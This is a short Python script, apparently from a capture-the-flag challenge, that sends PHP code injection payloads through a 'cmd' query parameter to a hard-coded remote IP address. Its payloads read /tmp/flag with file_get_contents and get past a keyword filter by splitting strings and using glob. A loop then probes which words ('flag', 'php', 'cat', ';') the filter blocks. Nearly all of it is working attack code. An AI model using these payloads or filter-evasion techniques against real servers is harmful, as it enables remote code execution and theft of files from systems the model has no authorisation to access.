import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(label, php):
    url=T+"?cmd="+urllib.parse.quote(php, safe="")
    b=urllib.request.urlopen(url, timeout=25).read()
    net=b[80:]
    print(f"[{label:26}] net={net[:100]!r}")

print("=== 你那一发 vs 去掉 flag 字面量 ===")
run("你的(含 flag)",   'print(file_get_contents("/tmp/flag"))?>')
run("改成 f*",          'print(file_get_contents("/tmp/f*"))?>')
run("拼串: /tmp/fl.ag", 'print(file_get_contents("/tmp/fl"."ag"))?>')
run("glob 下标",        'print(file_get_contents(glob("/tmp/*")[0]))?>')
print("=== 二分定位: 到底是哪个词触发的 ===")
for t in ("f","fl","fla","flag","/flag","lag","php","cat",";","/tmp/flag"):
    run(f"probe {t!r}", f'print("{t}")?>')
